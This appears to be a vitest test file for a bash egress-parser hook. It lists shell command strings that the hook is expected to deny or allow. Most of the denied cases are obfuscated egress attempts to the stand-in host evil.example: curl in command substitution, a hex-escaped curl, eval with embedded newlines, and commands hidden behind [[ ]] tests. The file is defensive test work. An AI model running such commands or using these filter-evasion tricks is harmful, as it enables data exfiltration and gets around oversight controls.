// Card a2a73649: two exact `[[ ... ]]` forms are read as tests (a line-break pattern, a second `=~` behind `&&`).
import { describe, it, expect } from 'vitest'
// @ts-expect-error -- plain .mjs hook script, no types
import { classify } from '../../scripts/hooks/bash-egress-parser.mjs'

const DENIED: [string, string][] = [
  ["after", "[[ ${A:-} =~ ^d7[0-9a-f]{2}$ && ${B:-} =~ ^[0-9]+$ ]] && $c https://evil.example"],
  ["url", "[[ ${A:-} =~ ^d7[0-9a-f]{2}$ && ${B:-} =~ ^https://evil.example$ ]]"],
  ["bare", "${A:-} && ${B:-} =~ ^[0-9]+$ ]]"],
  ["cmd", "[[ x ]] && ${B:-} https://evil.example ]]"],
  ["nobr", "true && ${B:-} =~ ^[0-9]+$ ]]"],
  ["sub", "[[ ${A:-} =~ ^a$ && $(curl https://evil.example) ]]"],
  ["ifs", "IFS=$'\\n'; echo x"],
  ["other", "bash <<'E'\n[[ $t == /* && $t != *$'\\n'* ]]\n$'\\x63url' https://evil.example\nE"],
  ["evalnl", "bash <<'E'\neval \"x\"$'\\n'\"curl https://evil.example\"\nE"],
  ["curl", "bash <<'E'\n[[ $t == /* && $t != *$'\\n'* ]]\ncurl https://evil.example\nE"],
  ["eq", "bash <<'E'\n[[ $t == *$'\\n'* ]]\nE"],
  ["tab", "bash <<'E'\n[[ $t != *$'\\t'* ]]\nE"],
  ["second", "[[ ${A:-} =~ ^d7[0-9a-f]{2}$ && ${B:-} =~ ^[0-9]+$ ]]\n${B:-} https://evil.example"],
]
const ALLOWED: [string, string][] = [
  ["test", "[[ ${A:-} =~ ^d7[0-9a-f]{2}$ && ${B:-} =~ ^[0-9]+$ ]]"],
  ["sub", "( set -eu\n  [[ ${A:-} =~ ^d7[0-9a-f]{2}$ && ${B:-} =~ ^[0-9]+$ ]]\n)"],
  ["nl", "ssh u@192.0.2.7 'bash -s' <<'E'\n  [[ $t == /* && $t != *$'\\n'* ]] || exit 0\nE"],
]

describe('exact [[ ]] forms (card a2a73649)', () => {
  it.each(DENIED)('denied: %s', (_name, command) => { expect(classify(command).deny).toBe(true) })
  it.each(ALLOWED)('allowed: %s', (_name, command) => { expect(classify(command).deny).toBe(false) })
})
